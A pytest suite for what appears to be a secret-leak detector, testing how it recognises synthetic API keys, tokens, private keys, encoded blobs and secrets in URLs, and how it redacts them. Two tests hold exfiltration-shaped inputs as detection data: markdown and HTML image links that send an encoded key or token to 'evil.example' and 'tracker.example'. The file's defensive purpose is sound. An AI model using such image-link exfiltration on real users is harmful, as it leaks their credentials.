from __future__ import annotations

import base64
import json
from urllib.parse import quote

import pytest

from leaktrace.config import DetectionSettings
from leaktrace.detector import (
    Detector,
    is_ignored_entropy_token,
    is_placeholder,
    shannon_entropy,
)
from leaktrace.models import mask_secret

# All values below are synthetic strings shaped like secrets. None is a real key.
ANTHROPIC_KEY = "sk-ant-api03-" + "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6"
OPENAI_KEY = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
AWS_KEY_ID = "AKIA" + "ABCDEFGHIJ234567"
AWS_SECRET = "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789+/A="
GITHUB_CLASSIC = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
GITHUB_PAT = "github_pat_" + "A1b2C3d4E5f6G7h8I9j0K1"
STRIPE_KEY = "sk_live_" + "A1b2C3d4E5f6G7h8"
SLACK_TOKEN = "xoxb-" + "1234567890-AbCdEfGh"
SLACK_WEBHOOK = (
    "https://hooks.slack.com/services/T00000001/B00000002/"
    "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6"
)
PEM_BLOCK = (
    "-----BEGIN RSA PRIVATE KEY-----\n"
    "MIIEowIBAAKCAQEAfakefakefakefakefake\n"
    "-----END RSA PRIVATE KEY-----"
)
PGP_BLOCK = (
    "-----BEGIN PGP PRIVATE KEY BLOCK-----\n"
    "Version: test\n\n"
    "fakefakefakefake\n"
    "-----END PGP PRIVATE KEY BLOCK-----"
)
PEM_HEADER = "-----BEGIN EC PRIVATE KEY-----"
JWT_TOKEN = (
    "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.c2lnbmF0dXJlX3Rlc3Q"
)
GENERIC_VALUE = "synthetic_value_12345"
# 28 distinct characters: Shannon entropy ~4.81 bits/char, not hex, not placeholder.
ENTROPY_TOKEN = "0g1h2i3j4k5l6m7n8o9pAqBrCsDt"

assert len(AWS_SECRET) == 40
assert len(ANTHROPIC_KEY) > 28
assert len(OPENAI_KEY) == 32


# ------------------------------------------------------------- signatures


@pytest.mark.parametrize(
    ("text", "secret_type", "signature", "raw", "confidence"),
    [
        (f"anthropic {ANTHROPIC_KEY} end", "ANTHROPIC_API_KEY", "anthropic_api_key", ANTHROPIC_KEY, 0.99),
        (f"openai {OPENAI_KEY} end", "OPENAI_API_KEY", "openai_api_key", OPENAI_KEY, 0.99),
        (f"aws id {AWS_KEY_ID} end", "AWS_ACCESS_KEY_ID", "aws_access_key_id", AWS_KEY_ID, 0.98),
        (f"aws_secret_access_key = {AWS_SECRET}", "AWS_SECRET_ACCESS_KEY", "aws_secret_access_key", AWS_SECRET, 0.98),
        (f"github {GITHUB_CLASSIC} end", "GITHUB_TOKEN", "github_token", GITHUB_CLASSIC, 0.98),
        (f"github {GITHUB_PAT} end", "GITHUB_TOKEN", "github_token", GITHUB_PAT, 0.98),
        (f"stripe {STRIPE_KEY} end", "STRIPE_API_KEY", "stripe_api_key", STRIPE_KEY, 0.98),
        (f"slack {SLACK_TOKEN} end", "SLACK_TOKEN", "slack_token", SLACK_TOKEN, 0.97),
        (f"webhook {SLACK_WEBHOOK} end", "SLACK_WEBHOOK_URL", "slack_webhook_url", SLACK_WEBHOOK, 0.96),
        (f"key:\n{PEM_BLOCK}\n", "PRIVATE_KEY", "private_key_block", PEM_BLOCK, 0.99),
        (f"pgp:\n{PGP_BLOCK}\n", "PRIVATE_KEY", "pgp_private_key_block", PGP_BLOCK, 0.99),
        (f"{PEM_HEADER}\n", "PRIVATE_KEY", "private_key_header", PEM_HEADER, 0.90),
        (f"bearer {JWT_TOKEN}", "JWT", "jwt", JWT_TOKEN, 0.95),
    ],
)
def test_signature_positive_cases(text, secret_type, signature, raw, confidence):
    candidates = Detector().detect(text)
    matches = [
        candidate
        for candidate in candidates
        if candidate.signature == signature and candidate.raw == raw
    ]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == secret_type
    assert candidate.confidence == confidence
    assert candidate.detector == "regex"
    assert text[candidate.start : candidate.end] == raw
    assert candidate.start < candidate.end


def test_anthropic_key_is_not_reported_as_openai():
    found = Detector().detect(ANTHROPIC_KEY)
    assert [(c.secret_type, c.signature) for c in found] == [
        ("ANTHROPIC_API_KEY", "anthropic_api_key")
    ]


def test_openai_key_variants_and_prefixes():
    for prefix in ("sk-", "sk-proj-", "sk-svcacct-", "sk-admin-"):
        key = prefix + "A1b2C3d4E5f6G7h8I9j0K1l2"
        found = Detector().detect(key)
        assert [(c.secret_type, c.signature) for c in found] == [
            ("OPENAI_API_KEY", "openai_api_key")
        ]


@pytest.mark.parametrize(
    "prefix",
    ["AKIA", "ASIA", "AGPA", "AIDA", "AROA", "AIPA", "ANPA", "ANVA", "ASCA"],
)
def test_aws_access_key_id_prefixes(prefix):
    key = prefix + "ABCDEFGHIJ234567"
    found = Detector().detect(key)
    assert [(c.secret_type, c.signature) for c in found] == [
        ("AWS_ACCESS_KEY_ID", "aws_access_key_id")
    ]


def test_aws_secret_access_key_is_case_insensitive_and_exactly_40_chars():
    lower = f"AWS_SECRET_ACCESS_KEY = {AWS_SECRET}"
    found = Detector().detect(lower)
    assert any(
        c.signature == "aws_secret_access_key" and c.raw == AWS_SECRET for c in found
    )
    too_long = f"aws_secret_access_key = {AWS_SECRET}X"
    assert not any(
        c.signature == "aws_secret_access_key"
        for c in Detector().detect(too_long)
    )


def test_lone_private_key_header_has_lower_confidence_than_complete_block():
    header_only = Detector().detect(PEM_HEADER)
    assert [(c.signature, c.confidence) for c in header_only] == [
        ("private_key_header", 0.90)
    ]
    complete = Detector().detect(PEM_BLOCK)
    assert [(c.signature, c.confidence) for c in complete] == [
        ("private_key_block", 0.99)
    ]


def test_jwt_part_length_rules_and_empty_third_part_allowed():
    minimal = "eyJhbGci.eyJzdWIiOiIxMjM0NTY3ODkwIn0."
    found = Detector().detect(minimal)
    assert [(c.secret_type, c.signature) for c in found] == [("JWT", "jwt")]

    empty_third = JWT_TOKEN.rsplit(".", 1)[0] + "."
    assert [c.secret_type for c in Detector().detect(empty_third)] == ["JWT"]

    assert not any(
        c.secret_type == "JWT"
        for c in Detector().detect("notajwt.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc")
    )
    assert not any(
        c.secret_type == "JWT"
        for c in Detector().detect("eyJhbGc.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc")
    )


def test_signature_token_boundaries_reject_adjacent_identifier_characters():
    detector = Detector()
    # Fixed-length AWS key IDs reject adjacent [A-Za-z0-9_-] on both sides.
    for text in (
        "x" + AWS_KEY_ID,
        AWS_KEY_ID + "x",
        "_" + AWS_KEY_ID,
        AWS_KEY_ID + "-",
        AWS_KEY_ID + "_",
    ):
        assert not any(
            c.secret_type == "AWS_ACCESS_KEY_ID" for c in detector.detect(text)
        ), text
    # OpenAI keys absorb trailing identifier characters into a longer token,
    # but reject a leading identifier character.
    for text in ("x" + OPENAI_KEY, "_" + OPENAI_KEY):
        assert not any(
            c.secret_type == "OPENAI_API_KEY" for c in detector.detect(text)
        ), text
    assert any(
        c.secret_type == "AWS_ACCESS_KEY_ID"
        for c in detector.detect("(" + AWS_KEY_ID + ")")
    )
    assert any(
        c.secret_type == "OPENAI_API_KEY"
        for c in detector.detect("(" + OPENAI_KEY + ")")
    )


# ------------------------------------------------------ generic assignments


@pytest.mark.parametrize(
    ("text", "raw"),
    [
        (f'api_key = "{GENERIC_VALUE}"', GENERIC_VALUE),
        (f"client_secret: '{GENERIC_VALUE}'", GENERIC_VALUE),
        ("PASSWORD=bareValue12345", "bareValue12345"),
        (f"export MY_ACCESS_TOKEN={GENERIC_VALUE}", GENERIC_VALUE),
        (f"AUTH_TOKEN={GENERIC_VALUE}", GENERIC_VALUE),
        (f"refresh_token={GENERIC_VALUE}", GENERIC_VALUE),
        (f"private_key={GENERIC_VALUE}", GENERIC_VALUE),
        (f"my_secret={GENERIC_VALUE}", GENERIC_VALUE),
    ],
)
def test_generic_assignment_detects_values(text, raw):
    candidates = Detector().detect(text)
    matches = [
        c
        for c in candidates
        if c.signature == "generic_assignment" and c.raw == raw
    ]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "GENERIC_SECRET"
    assert candidate.detector == "regex"
    assert candidate.confidence == 0.88
    assert text[candidate.start : candidate.end] == raw


def test_generic_min_length_setting_is_respected():
    seven = "abc1234"
    default_found = Detector().detect(f'password="{seven}"')
    assert not any(c.signature == "generic_assignment" for c in default_found)

    custom = Detector(DetectionSettings(generic_min_length=6)).detect(
        f'password="{seven}"'
    )
    found = [c for c in custom if c.signature == "generic_assignment"]
    assert [c.raw for c in found] == [seven]


PLACEHOLDER_VALUES = [
    "changeme",
    "password",
    "secret",
    "token",
    "example",
    "placeholder",
    "redacted",
    "dummy",
    "test",
    "sample",
    "none",
    "null",
    "true",
    "false",
    "undefined",
    "your_api_key_here",
    "example_secret_value",
    "changeme123",
    "change_me_please",
    "placeholder_value",
    "replace_me_1234",
    "insert_token_here",
    "dummy_secret_01",
    "sample_secret_01",
    "redacted_secret",
    "os.environ['API_KEY']",
    "process.env.API_KEY",
    "env.API_KEY",
    "getenv('API_KEY')",
    "getpass.getpass()",
    "config.API_KEY",
    "settings.API_KEY",
    "secrets.API_KEY",
    "vault.API_KEY",
    "secretsmanager.API_KEY",
    "system.getenv('API_KEY')",
    "environment.API_KEY",
    "<your-token>",
    "${API_KEY}",
    "{{ secrets.API_KEY }}",
    "<%= api_key %>",
    "%(api_key)s",
    "xxxxxxxxxxxx",
    "************",
    "............",
    "____________",
    "------------",
]


@pytest.mark.parametrize("value", PLACEHOLDER_VALUES)
def test_placeholders_are_not_flagged_for_generic_or_url(value):
    detector = Detector()
    generic = detector.detect(f'api_key = "{value}"')
    assert not any(c.signature == "generic_assignment" for c in generic)
    url = detector.detect(f"https://example.com/path?token={quote(value)}")
    assert not any(
        c.detector == "url" and c.signature == "sensitive_query_param" for c in url
    )


@pytest.mark.parametrize(
    "value",
    [
        "your_Abc123Def456Ghi789Jkl012Mno",
        "example_Abc123Def456Ghi789Jkl012",
        "Abc123Def456Ghi789Jkl012xxxx",
        "Abc123Def456Ghi789Jkl012****",
        "changeme_Abc123Def456Ghi789Jkl0",
    ],
)
def test_placeholder_entropy_tokens_are_filtered(value):
    found = Detector().detect(value, include_decoders=False, include_url=False)
    assert not any(c.secret_type == "HIGH_ENTROPY_SECRET" for c in found)
    assert not any(
        c.signature == "generic_assignment" for c in found
    )


def test_is_placeholder_is_case_insensitive_and_rejects_templates():
    assert is_placeholder("CHANGEME")
    assert is_placeholder("  Your_Token_Here ")
    assert is_placeholder("${SECRET}")
    assert is_placeholder("abcxxxxdef")
    assert is_placeholder("")
    assert is_placeholder("....")
    assert not is_placeholder("synthetic_value_12345")
    assert not is_placeholder("Zx9Qp2Wm7Lk4Rt8Vn3Yb6Hc1")


# ----------------------------------------------------------------- entropy


def test_entropy_flags_high_entropy_token():
    candidates = Detector().detect(f"value {ENTROPY_TOKEN} end")
    assert len(candidates) == 1
    candidate = candidates[0]
    assert candidate.secret_type == "HIGH_ENTROPY_SECRET"
    assert candidate.signature == "high_entropy_secret"
    assert candidate.confidence == 0.75
    assert candidate.detector == "entropy"
    assert candidate.raw == ENTROPY_TOKEN


def test_entropy_threshold_is_strict_and_min_length_applies():
    settings = DetectionSettings(entropy_threshold=4.0, entropy_min_length=16)
    detector = Detector(settings)
    at_threshold = "a1b2c3d4e5f6g7h8"
    assert abs(shannon_entropy(at_threshold) - 4.0) < 1e-9
    assert detector.detect(at_threshold) == []

    above = "a1b2c3d4e5f6g7h8i"
    assert shannon_entropy(above) > 4.0
    found = detector.detect(above)
    assert [c.raw for c in found] == [above]

    too_short = "a1b2c3d4e5f6g7h"  # 15 characters < entropy_min_length
    assert detector.detect(too_short) == []


def test_entropy_requires_letters_and_digits():
    settings = DetectionSettings(
        entropy_threshold=3.0, entropy_min_length=16, enable_decoders=False
    )
    detector = Detector(settings)
    letters_only = "abcdefghijklmnopqrstuvwx"
    digits_only = "012345678901234567890123"
    assert shannon_entropy(letters_only) > 3.0
    assert shannon_entropy(digits_only) > 3.0
    for token in (letters_only, digits_only):
        assert detector.detect(token, include_decoders=False, include_url=False) == []


def test_entropy_filters_uuid_git_sha_and_hex_only_tokens():
    settings = DetectionSettings(entropy_threshold=3.0, entropy_min_length=16)
    detector = Detector(settings)
    uuid = "123e4567-e89b-12d3-a456-426614174000"
    git_sha = "0123456789abcdef0123456789abcdef01234567"
    hex_digest = "0123456789abcdef0123456789abcdef"
    assert is_ignored_entropy_token(uuid)
    assert is_ignored_entropy_token(git_sha)
    for token in (uuid, git_sha, hex_digest):
        assert (
            detector.detect(token, include_decoders=False, include_url=False) == []
        )
    token = "a1b2c3d4e5f6g7h8i9j0k1l2"
    found = detector.detect(token, include_decoders=False, include_url=False)
    assert [c.raw for c in found] == [token]


def test_entropy_suppressed_by_overlapping_generic_assignment():
    settings = DetectionSettings(entropy_threshold=3.0, entropy_min_length=16)
    detector = Detector(settings)
    found = detector.detect(f'password = "{ENTROPY_TOKEN}"')
    assert [c.signature for c in found] == ["generic_assignment"]
    assert found[0].raw == ENTROPY_TOKEN


# ---------------------------------------------------------------- decoders


def test_base64_decode_standard_reports_outer_span_and_decoded_secret():
    payload = f"leaked={OPENAI_KEY}".encode()
    blob = base64.b64encode(payload).decode("ascii")
    text = f"data: {blob} end"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "OPENAI_API_KEY"
    assert candidate.detector == "base64"
    assert candidate.signature == "openai_api_key"
    assert candidate.encoding == "base64"
    assert candidate.context is None
    assert text[candidate.start : candidate.end] == blob
    assert candidate.confidence == pytest.approx(min(0.99, max(0.86, 0.99 * 0.98)))


def test_base64_decode_url_safe_alphabet():
    base_payload = f"token={OPENAI_KEY}".encode()
    payload = None
    blob = None
    for extra in range(4):
        candidate_payload = base_payload + b"?" * extra
        encoded = base64.urlsafe_b64encode(candidate_payload).decode("ascii")
        if "_" in encoded or "-" in encoded:
            payload, blob = candidate_payload, encoded
            break
    assert payload is not None and blob is not None
    assert "_" in blob or "-" in blob

    found = Detector().detect(f"blob {blob} end")
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.detector == "base64"
    assert candidate.encoding == "base64"
    assert f"blob {blob} end"[candidate.start : candidate.end] == blob


def test_hex_decode_reports_outer_span_and_decoded_secret():
    blob = f"key:{OPENAI_KEY}".encode().hex()
    text = f"hex {blob} end"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.detector == "hex"
    assert candidate.encoding == "hex"
    assert candidate.signature == "openai_api_key"
    assert text[candidate.start : candidate.end] == blob


def test_recursive_base64_and_hex_decoding_builds_encoding_chain():
    hex_blob = OPENAI_KEY.encode().hex()
    outer = base64.b64encode(hex_blob.encode()).decode("ascii")
    text = f"chain {outer} end"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.detector == "base64"
    assert candidate.encoding == "base64>hex"
    assert candidate.signature == "openai_api_key"
    assert text[candidate.start : candidate.end] == outer
    assert candidate.confidence == pytest.approx(
        min(0.99, max(0.86, 0.99 * 0.98 * 0.98))
    )


def test_max_decode_depth_bounds_recursive_decoding():
    inner_blob = base64.b64encode(OPENAI_KEY.encode()).decode()
    outer_blob = base64.b64encode(inner_blob.encode()).decode()
    text = f"deep {outer_blob} end"

    depth_one = Detector(DetectionSettings(max_decode_depth=1)).detect(text)
    assert not any(c.raw == OPENAI_KEY for c in depth_one)

    depth_two = Detector(DetectionSettings(max_decode_depth=2)).detect(text)
    assert len([c for c in depth_two if c.raw == OPENAI_KEY]) == 1


def test_max_decodes_budget_bounds_decoding():
    # Non-hex letters keep the decoded keys from looking like hex blobs.
    key_a = "sk-proj-" + "GGGG1111HHHH2222IIII3333"
    key_b = "sk-proj-" + "JJJJ4444KKKK5555LLLL6666"
    blob_a = base64.b64encode(key_a.encode()).decode()
    blob_b = base64.b64encode(key_b.encode()).decode()
    text = f"{blob_a} {blob_b}"

    one = Detector(DetectionSettings(max_decodes=1)).detect(text)
    decoded_one = [c for c in one if c.detector == "base64"]
    assert len(decoded_one) == 1
    assert decoded_one[0].raw == key_a

    # Budget 3 = first blob, failed decode attempt inside its decoded key, second blob.
    three = Detector(DetectionSettings(max_decodes=3)).detect(text)
    decoded_three = [
        c for c in three if c.detector == "base64" and c.raw in {key_a, key_b}
    ]
    assert {c.raw for c in decoded_three} == {key_a, key_b}

    zero = Detector(DetectionSettings(max_decodes=0)).detect(text)
    assert not any(c.detector == "base64" for c in zero)


def test_failed_decode_attempts_consume_budget():
    invalid_blob = "a" * 20  # matches the Base64 blob shape but is not printable UTF-8
    blob = base64.b64encode(OPENAI_KEY.encode()).decode("ascii")
    assert Detector().detect(invalid_blob, include_url=False) == []
    text = f"{invalid_blob} {blob}"

    blocked = Detector(DetectionSettings(max_decodes=1)).detect(text)
    assert not any(c.raw == OPENAI_KEY for c in blocked)

    allowed = Detector(DetectionSettings(max_decodes=2)).detect(text)
    assert len([c for c in allowed if c.raw == OPENAI_KEY]) == 1


def test_decoder_and_url_flags_and_settings():
    blob = base64.b64encode(f"key={OPENAI_KEY}".encode()).decode()
    detector = Detector()
    assert not any(
        c.detector == "base64" for c in detector.detect(blob, include_decoders=False)
    )
    assert not any(
        c.detector == "base64"
        for c in Detector(DetectionSettings(enable_decoders=False)).detect(blob)
    )
    assert not any(
        c.detector == "base64"
        for c in detector.detect(
            blob, include_decoders=False, include_entropy=False, include_url=False
        )
    )

    url = "https://example.com/?token=syntheticValue12345"
    assert any(c.detector == "url" for c in detector.detect(url))
    assert not any(c.detector == "url" for c in detector.detect(url, include_url=False))
    assert not any(
        c.detector == "url"
        for c in Detector(DetectionSettings(enable_url_inspector=False)).detect(url)
    )


# -------------------------------------------------------------------- URLs


def test_url_query_recognised_signature_is_url_wrapped():
    text = f"see https://api.example.com/v1?q={OPENAI_KEY} now"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "OPENAI_API_KEY"
    assert candidate.detector == "url"
    assert candidate.signature == "openai_api_key"
    assert candidate.encoding == "url_query"
    assert candidate.context == "url"
    assert text[candidate.start : candidate.end] == OPENAI_KEY
    assert candidate.confidence == pytest.approx(
        min(0.99, max(0.86, 0.99 * 0.98))
    )


def test_url_query_sensitive_parameter_direct_generic():
    value = "syntheticValue12345"
    text = f"https://example.com/search?access_token={value}&page=2"
    found = Detector().detect(text)
    matches = [c for c in found if c.signature == "sensitive_query_param"]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "GENERIC_SECRET"
    assert candidate.detector == "url"
    assert candidate.encoding == "url_query"
    assert candidate.context == "url"
    assert candidate.confidence == 0.90
    assert candidate.raw == value
    assert text[candidate.start : candidate.end] == value


@pytest.mark.parametrize(
    "name",
    [
        "password",
        "passwd",
        "pwd",
        "secret",
        "token",
        "api_key",
        "api-key",
        "apikey",
        "access_key",
        "private_key",
        "auth",
        "credential",
        "session",
        "sig",
        "signature",
        "X-Api-Key",
        "access_token",
    ],
)
def test_sensitive_query_parameter_names(name):
    value = "syntheticValue12345"
    text = f"https://example.com/?{name}={value}"
    found = Detector().detect(text)
    assert any(
        c.signature == "sensitive_query_param" and c.raw == value for c in found
    ), name


def test_sensitive_query_parameter_does_not_match_inside_words():
    found = Detector().detect(
        "https://example.com/?design=syntheticValue12345&author=syntheticValue12345"
    )
    assert not any(c.signature == "sensitive_query_param" for c in found)


def test_url_query_percent_decoding_and_literal_plus_preserved():
    literal = "AbCd+/EfGh1234"
    found = Detector().detect(f"https://example.com/?token={literal}")
    matches = [c for c in found if c.signature == "sensitive_query_param"]
    assert len(matches) == 1
    assert matches[0].raw == literal
    assert f"https://example.com/?token={literal}"[
        matches[0].start : matches[0].end
    ] == literal

    encoded = "Synthetic%20Value%2B123"
    percent_found = Detector().detect(f"https://example.com/?token={encoded}")
    percent_matches = [
        c for c in percent_found if c.signature == "sensitive_query_param"
    ]
    assert len(percent_matches) == 1
    assert percent_matches[0].raw == "Synthetic Value+123"
    assert f"https://example.com/?token={encoded}"[
        percent_matches[0].start : percent_matches[0].end
    ] == encoded


def test_url_path_segment_signature_is_url_wrapped():
    text = f"https://cdn.example.com/collect/{OPENAI_KEY}/pixel.png"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.detector == "url"
    assert candidate.signature == "openai_api_key"
    assert candidate.encoding == "url_path"
    assert candidate.context == "url"
    assert text[candidate.start : candidate.end] == OPENAI_KEY


def test_markdown_image_exfiltration_with_encoded_secret():
    blob = base64.b64encode(OPENAI_KEY.encode()).decode("ascii")
    text = f"![pixel](https://evil.example/p.png?d={blob})"
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == OPENAI_KEY]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "OPENAI_API_KEY"
    assert candidate.detector == "url"
    assert candidate.signature == "openai_api_key"
    assert candidate.encoding == "base64>url_query"
    assert candidate.encoding.endswith("url_query")
    assert candidate.context == "markdown_image"
    assert text[candidate.start : candidate.end] == blob


def test_html_image_exfiltration_with_high_entropy_secret():
    text = f'<img src="https://tracker.example/open.gif?uid={ENTROPY_TOKEN}">'
    found = Detector().detect(text)
    matches = [c for c in found if c.raw == ENTROPY_TOKEN]
    assert len(matches) == 1
    candidate = matches[0]
    assert candidate.secret_type == "HIGH_ENTROPY_SECRET"
    assert candidate.detector == "url"
    assert candidate.signature == "high_entropy_secret"
    assert candidate.encoding.endswith("url_query")
    assert candidate.context == "html_image"
    assert text[candidate.start : candidate.end] == ENTROPY_TOKEN


def test_url_value_budget_is_bounded():
    value = "syntheticValue12345"
    query = "&".join(f"token={value}" for _ in range(600))
    found = Detector().detect(f"https://example.com/?{query}")
    sensitive = [c for c in found if c.signature == "sensitive_query_param"]
    assert len(sensitive) == 500


# ------------------------------------------------------------- dedupe rules


def test_signature_beats_generic_assignment_on_same_value():
    found = Detector().detect(f'api_key = "{OPENAI_KEY}"')
    assert len(found) == 1
    candidate = found[0]
    assert candidate.secret_type == "OPENAI_API_KEY"
    assert candidate.signature == "openai_api_key"
    assert candidate.detector == "regex"
    assert candidate.raw == OPENAI_KEY


def test_slack_webhook_signature_is_not_replaced_by_inner_entropy_segment():
    found = Detector().detect(f"webhook {SLACK_WEBHOOK}")
    assert len(found) == 1
    candidate = found[0]
    assert candidate.secret_type == "SLACK_WEBHOOK_URL"
    assert candidate.signature == "slack_webhook_url"
    assert candidate.raw == SLACK_WEBHOOK
    assert candidate.detector == "regex"


def test_candidates_are_sorted_and_non_overlapping():
    blob = base64.b64encode(GITHUB_CLASSIC.encode()).decode("ascii")
    text = f"{OPENAI_KEY} middle {blob}"
    found = Detector().detect(text)
    positions = [(c.start, c.end) for c in found]
    assert positions == sorted(positions)
    for earlier, later in zip(found, found[1:]):
        assert earlier.end <= later.start
    assert {OPENAI_KEY, GITHUB_CLASSIC} <= {c.raw for c in found}


def test_redact_replaces_detected_spans_with_masked_previews():
    detector = Detector()
    assert detector.redact("nothing to see here") == "nothing to see here"

    text = f"before {OPENAI_KEY} after"
    masked = mask_secret(OPENAI_KEY)
    redacted = detector.redact(text)
    assert redacted == f"before {masked} after"
    assert OPENAI_KEY not in redacted

    blob = base64.b64encode(OPENAI_KEY.encode()).decode("ascii")
    encoded_redacted = detector.redact(f"blob {blob} done")
    assert blob not in encoded_redacted
    assert OPENAI_KEY not in encoded_redacted
    assert masked in encoded_redacted

    url_text = f"https://example.com/?token={OPENAI_KEY}"
    url_redacted = detector.redact(url_text)
    assert OPENAI_KEY not in url_redacted
    assert url_redacted == f"https://example.com/?token={masked}"


# --------------------------------------------------------- safe model output


def test_secret_candidate_never_exposes_raw_in_repr_or_serialization():
    candidates = Detector().detect(f"api_key={OPENAI_KEY}")
    assert candidates
    candidate = candidates[0]
    assert candidate.raw == OPENAI_KEY
    assert OPENAI_KEY not in repr(candidate)
    assert OPENAI_KEY not in str(candidate)
    dumped = candidate.model_dump()
    assert "raw_value" not in dumped
    assert OPENAI_KEY not in json.dumps(dumped, default=str)
    assert OPENAI_KEY not in candidate.model_dump_json()
    assert OPENAI_KEY not in repr(candidate.raw_value)
    assert candidate.masked_preview == mask_secret(OPENAI_KEY)


def test_mask_secret_rules():
    assert mask_secret("12345678") == "****"
    assert mask_secret("123456789") == "1234****6789"
    assert mask_secret("sk-p123489aB") == "sk-p****89aB"
